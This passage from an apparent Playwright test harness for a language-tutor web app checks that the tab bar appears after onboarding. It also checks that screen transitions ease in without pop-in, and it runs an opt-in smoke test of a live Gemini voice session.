      assert(start.tabHidden, 'tab bar showed during onboarding (should be hidden until completion)');
      // Drive the real flow: pick native → pick a language → Continue (= finishOnboarding()).
      await page.click('#nativeLangList .onboard-item');
      await page.waitForTimeout(500);                 // pickNativeLang advances to the pick screen (300ms timer)
      await page.click('#pickLangList .onboard-item'); // selects a language → enables Continue
      await page.waitForTimeout(150);
      await page.click('#onboardContinue');            // finishOnboarding(); disabled until a language is picked
      await page.waitForTimeout(250);                  // NO reload
      const after = await page.evaluate(() => ({
        tabDisplay: getComputedStyle(document.getElementById('tabBar')).display,
        tabVisibleClass: document.getElementById('tabBar').classList.contains('visible'),
        onboardingActive: !!document.querySelector('.onboard-screen.active'),
        chromeBack: getComputedStyle(document.querySelector('.header-right')).display !== 'none',
        caseBoardBack: getComputedStyle(document.getElementById('caseBoard')).display !== 'none',
      }));
      await context.close();
      assert(after.onboardingActive === false, 'an .onboard-screen is still .active after finishOnboarding');
      eq(after.tabDisplay, 'flex', 'mobile bottom tab bar is not displayed right after onboarding — finishOnboarding() must call showTabBar() (no reload)');
      assert(after.tabVisibleClass, 'tab bar lacks the .visible class after finishOnboarding');
      assert(after.chromeBack, 'header chrome did not return after onboarding (:has gate did not release)');
      assert(after.caseBoardBack, 'Case Board did not return after onboarding (:has gate did not release)');
    });

    // ════════════════════════════════════════════════════════════════════════
    // MOTION JANK — generalize the "appears DELAYED then ABRUPT" pop-in class. For
    // each transition/entry, sample the target's computed opacity/transform EVERY
    // animation frame for ~700ms after the trigger and assert it actually EASES IN:
    //   (a) a CSS transition/animation exists on entry (not an instant display toggle)
    //   (b) its duration is ~120–700ms
    //   (c) it ANIMATES — intermediate opacity/transform values, not a single 0→1 jump
    //   (d) no dead-delay >150ms where it stays invisible then snaps in
    // Catches pop-in, no-easing, and delayed-then-abrupt by machine, not by eye.
    // RED until delta's global-motion layer lands (screens currently display-toggle;
    // .just-talk-wrap has a 0.15s-delayed 0.7s fadeUp — the reported jank).
    group('Motion jank — transitions must ease in (no pop-in / dead-delay)');
    const durMs = (v) => !v ? 0 : Math.max(0, ...String(v).split(',').map(x => {
      x = x.trim(); return x.endsWith('ms') ? parseFloat(x) : x.endsWith('s') ? parseFloat(x) * 1000 : 0;
    }));
    async function motionProbe({ setup, trigger, selector, win = 700 }) {
      const context = await browser.newContext({ viewport: MOBILE });
      await context.addInitScript(seedMobileHome);
      const page = await context.newPage();
      await page.goto(BASE(port), { waitUntil: 'load' });
      await page.waitForTimeout(700);
      if (setup) { await page.evaluate(setup); await page.waitForTimeout(450); }
      const data = await page.evaluate(({ trigger, selector, win }) => new Promise(resolve => {
        const t0 = performance.now();
        try { (0, eval)(trigger); } catch (e) { resolve({ error: 'trigger threw: ' + (e.message || e) }); return; }
        const samples = []; let css = null;
        (function frame() {
          const now = performance.now() - t0;
          const el = document.querySelector(selector);
          const s = { t: now, exists: !!el };
          if (el) {
            const cs = getComputedStyle(el);
            s.opacity = parseFloat(cs.opacity);
            s.transform = cs.transform;
            s.visible = cs.display !== 'none' && cs.visibility !== 'hidden';
            if (!css) css = { td: cs.transitionDuration, tp: cs.transitionProperty, an: cs.animationName, ad: cs.animationDuration, adel: cs.animationDelay, tdel: cs.transitionDelay };
          }
          samples.push(s);
          if (now < win) requestAnimationFrame(frame); else resolve({ samples, css });
        })();
      }), { trigger, selector, win });
      await context.close();
      return data;
    }
    function assertEasedIn(d, name) {
      assert(!d.error, `${name}: ${d.error}`);
      const css = d.css || {};
      const transMs = durMs(css.td), animMs = durMs(css.ad);
      const hasTransition = transMs > 0 && /opacity|transform|all/.test(css.tp || '');
      const hasAnim = css.an && css.an !== 'none' && animMs > 0;
      // (a) something animates on entry
      assert(hasTransition || hasAnim,
        `${name}: POP-IN — no opacity/transform transition or animation on entry (instant display toggle)`);
      // (b) duration in range
      const dur = hasAnim ? animMs : transMs;
      assert(dur >= 120 && dur <= 700, `${name}: entry duration ${dur}ms outside ~120–700ms`);
      // (c) really interpolates (intermediate opacity OR transform actually changes)
      const vis = d.samples.filter(s => s.exists && s.visible && typeof s.opacity === 'number');
      const interOpacity = vis.some(s => s.opacity > 0.05 && s.opacity < 0.95);
      const moves = new Set(vis.map(s => s.transform)).size > 2;
      assert(interOpacity || moves,
        `${name}: POP-IN — element jumps to its final state with no intermediate opacity/transform (single-frame appear)`);
      // (d) no dead-delay before motion starts. Measure the CSS animation/transition
      // DELAY directly (precise) rather than rAF-first-paint-from-trigger, which would
      // also count unrelated DOM-rebuild latency (e.g. goHome rebuilding the home view).
      // Also require the element to actually become visible (not stuck hidden).
      const firstVis = vis.find(s => s.opacity > 0.05);
      assert(firstVis, `${name}: element never became visible within ${d.samples.at(-1)?.t | 0}ms (stuck hidden)`);
      const delayMs = Math.max(durMs(css.adel), durMs(css.tdel));
      assert(delayMs <= 150,
        `${name}: DEAD-DELAY — ${delayMs}ms CSS animation/transition delay before motion starts (>150ms reads as delayed-then-abrupt)`);
    }

    await test('quest→home: "Just Talk Now" eases in (the reported jank)', async () => {
      assertEasedIn(await motionProbe({ setup: `showProgress();`, trigger: `goHome();`, selector: '#justTalkWrap' }),
        'Just-Talk-Now (quest→home)');
    });
    await test('home→progress (quest): screen eases in, not a display-toggle pop', async () => {
      assertEasedIn(await motionProbe({ trigger: `showProgress();`, selector: '#progressScreen' }),
        'Progress screen entry');
    });
    await test('review-cards entry eases in', async () => {
      assertEasedIn(await motionProbe({ trigger: `showSrsReview();`, selector: '#reviewCardsScreen' }),
        'Review-cards screen entry');
    });
    await test('settings modal opens with an eased transition', async () => {
      assertEasedIn(await motionProbe({ trigger: `openSettings();`, selector: '#settingsModal .modal' }),
        'Settings modal open');
    });
    await test('home→ready screen eases in', async () => {
      assertEasedIn(await motionProbe({ trigger: `window.selectLang({dataset:{lang:'spanish'}});`, selector: '#readyScreen' }),
        'Ready screen entry');
    });

    // ════════════════════════════════════════════════════════════════════════
    // LIVE SPEAK-loop smoke test — connects a REAL Gemini Live session headless to
    // prove the in-session UI renders (status Connected + mic/end/timer controls),
    // not just the pre-connect screens. OPT-IN ONLY: runs with WATSON_LIVE=1 AND a
    // local key at ~/watson-tutor/.gemini-key. Skipped by default — the key is
    // rate-capped and this can't run in CI. The key is read at runtime, never logged
    // or committed; launches its own browser with fake mic so getUserMedia succeeds.
    group('Live SPEAK loop (opt-in: WATSON_LIVE=1 + local Gemini key)');
    {
      let liveKey = null;
      try { if (process.env.WATSON_LIVE === '1') liveKey = readFileSync(`${process.env.HOME}/watson-tutor/.gemini-key`, 'utf8').trim(); } catch { /* no key */ }
      if (!liveKey) {
        skip('live session connects + renders in-session UI', 'set WATSON_LIVE=1 with ~/watson-tutor/.gemini-key');
      } else {
        await test('live session connects + renders in-session UI (Connected + controls, 0 errors)', async () => {
          const lb = await chromium.launch({ headless: true, args: ['--use-fake-ui-for-media-stream', '--use-fake-device-for-media-stream'] });
          try {
            const lctx = await lb.newContext({ viewport: MOBILE, permissions: ['microphone'] });
            await lctx.addInitScript((k) => {
              localStorage.setItem('watson_native_lang', 'en');
              localStorage.setItem('watson_selected_langs', JSON.stringify(['es']));
              localStorage.setItem('watson_api_key', k);
            }, liveKey);
            const lp = await lctx.newPage();
            const perr = [];
            lp.on('pageerror', e => perr.push(String(e.message || e)));
            await lp.goto(BASE(port), { waitUntil: 'load' });
            await lp.waitForTimeout(600);
            await lp.evaluate(() => window.selectLang({ dataset: { lang: 'spanish' } }));
            await lp.waitForTimeout(300);
            await lp.evaluate(() => window.startSession());
            let snap = {};
            for (let i = 0; i < 18; i++) {
              await lp.waitForTimeout(1000);
              snap = await lp.evaluate(() => {
                const dot = document.getElementById('statusDot');
                return {
                  active: document.getElementById('sessionScreen').classList.contains('active'),
                  status: dot ? (dot.getAttribute('title') || '') : '',
                  controls: ['micBtn', 'endBtn', 'timer'].filter(id => document.getElementById(id)).length,
                };
              });
              if (snap.active && snap.status === 'Connected') break;
            }
            try { await lp.evaluate(() => window.endSession && window.endSession()); } catch { /* tear down → free quota */ }
            await lp.waitForTimeout(300);
            assert(snap.active, 'session screen never activated after connect');
            eq(snap.status, 'Connected', 'live session did not reach Connected status');
            eq(snap.controls, 3, 'in-session controls (mic/end/timer) missing');
            assert(perr.length === 0, `page errors during live session: ${JSON.stringify(perr)}`);
          } finally {
            await lb.close();
          }
        });
      }
    }

    await acc.context.close();
    await fresh.context.close();
    await home.context.close();
  } finally {
    await browser.close();
    py.kill('SIGTERM');
  }

  // ── summary ────────────────────────────────────────────────────────────────
  const skipped = results.filter(r => r.skipped).length;
  const passed = results.filter(r => r.ok && !r.skipped).length;
  const failed = results.filter(r => !r.ok);
  console.log(`\n${'─'.repeat(60)}`);
  console.log(`RESULT: ${passed}/${results.length - skipped} passed, ${failed.length} failed${skipped ? `, ${skipped} skipped` : ''}`);
  if (failed.length) {
    console.log('\nFAILURES:');
    for (const f of failed) console.log(`  ✗ [${f.group}] ${f.name}\n      ${f.err}`);
  }
  process.exit(failed.length ? 1 : 0);
}

main().catch(err => {
  console.error('\nHARNESS ERROR:', err.stack || err);
  process.exit(2);
});
